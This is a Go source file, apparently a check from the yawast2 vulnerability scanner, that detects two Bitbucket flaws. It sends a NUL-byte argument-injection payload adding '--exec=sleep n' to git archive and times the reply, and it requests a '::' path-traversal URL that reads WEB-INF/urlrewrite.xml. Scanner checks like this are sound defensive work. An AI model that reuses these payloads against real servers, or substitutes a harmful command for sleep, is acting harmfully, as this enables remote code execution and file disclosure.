package apps

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strconv"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Bitbucket{}) }

const (
	ruleBitbucketArchive  = "app.bitbucket.cve-2022-36804"
	ruleBitbucketResource = "app.bitbucket.cve-2026-21589"
	// bitbucketWebResource climbs out of a web resource's folder
	// (CVE-2026-21589); web.xml is refused there, urlrewrite.xml isn't.
	bitbucketWebResource = "/s/1.0/_/download/resources/com.atlassian.bitbucket.server.bitbucket-webpack-INTERNAL:avatar/avatar/..::..::..::..::..::WEB-INF::urlrewrite.xml"
)

// Bitbucket checks Atlassian Bitbucket Server and Data Center for
// CVE-2022-36804 (7.0 to 8.3, before 7.6.17, 7.17.10, 7.21.4, 8.0.3, 8.1.3,
// 8.2.2 and 8.3.1): the repository archive API passes its prefix to git
// archive, and a NUL byte in it starts new arguments, so --exec runs a
// command, for anyone who can read the repository (a public one: anyone).
// Exploited widely (CISA KEV).
//
// It lists public repositories (/rest/api/latest/repos, anonymously), and
// asks the first one's archive with prefix=x<NUL>--exec=sleep n #<NUL>
// --remote=origin, timed (several delays, with controls): the answer
// delayed as asked is the finding (firm; only sleep runs).
//
// And CVE-2026-21589 (before 9.4.26, 10.2.8 and 10.5.1): a web resource's
// download path with '::' for '/' climbs out of its folder;
// WEB-INF/urlrewrite.xml served that way is the finding (certain).
//
// It runs on Bitbucket (application-properties' displayName).
// Validated on 8.0.2 and 8.0.3 in test/labs/bitbucket.
type Bitbucket struct{}

func (Bitbucket) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.bitbucket",
		Name: "Atlassian Bitbucket archive argument injection (CVE-2022-36804)",
		Description: "On Bitbucket, asks a public repository's archive with a prefix that adds --exec=sleep n to git " +
			"archive, timed: the answer delayed as asked is the finding.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "bitbucket", "atlassian", "java", "cmdi", "rce"},
		Rules:         []string{ruleBitbucketArchive, ruleBitbucketResource},
	}
}

func (Bitbucket) Run(ctx context.Context, env *engine.Env) error {
	props, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/rest/api/latest/application-properties"}).String())
	var app struct {
		DisplayName string `json:"displayName"`
	}
	if err != nil || json.Unmarshal(props.Body, &app) != nil || app.DisplayName != "Bitbucket" {
		return nil
	}
	atlassianRead(ctx, env, atlassianFile{rule: ruleBitbucketResource, raw: bitbucketWebResource, direct: "/WEB-INF/urlrewrite.xml",
		marker: "<urlrewrite", name: "WEB-INF/urlrewrite.xml"}, webResourceHow)
	list, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/rest/api/latest/repos", RawQuery: "limit=5"}).String())
	if err != nil || list.Response.StatusCode != http.StatusOK {
		return nil
	}
	var repos struct {
		Values []struct {
			Slug    string `json:"slug"`
			Project struct {
				Key string `json:"key"`
			} `json:"project"`
		} `json:"values"`
	}
	if json.Unmarshal(list.Body, &repos) != nil || len(repos.Values) == 0 {
		return nil // no public repository: nothing anyone can archive
	}
	r := repos.Values[0]
	archive := env.Target.ResolveReference(&url.URL{Path: "/rest/api/latest/projects/" + url.PathEscape(r.Project.Key) +
		"/repos/" + url.PathEscape(r.Slug) + "/archive"})
	query := func(secs int) string {
		// git runs the command with the remote's path after it: the shell
		// comment drops that.
		cmd := "sleep " + strconv.Itoa(secs) + " #"
		if secs == 0 {
			cmd = "true #"
		}
		return "filename=x&at=x&path=x&prefix=x%00--exec=" + url.QueryEscape(cmd) + "%00--remote=origin"
	}
	var last *httpx.Exchange
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		u := *archive
		u.RawQuery = query(secs)
		ex, err := env.HTTP.Get(ctx, u.String())
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return nil
	}
	ev := last.Evidence()
	ev.Payload = query(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "repository": r.Project.Key + "/" + r.Slug,
		"shown": fmt.Sprintf("the archive's prefix, with a NUL byte and --exec=sleep n, delayed the answer as asked (%v, "+
			"with controls and the delay doubled): git archive took --exec and ran the command", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleBitbucketArchive, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: archive.String(), Method: http.MethodGet, Parameter: "prefix", ParameterIn: "query"},
		Evidence: ev})
	return nil
}
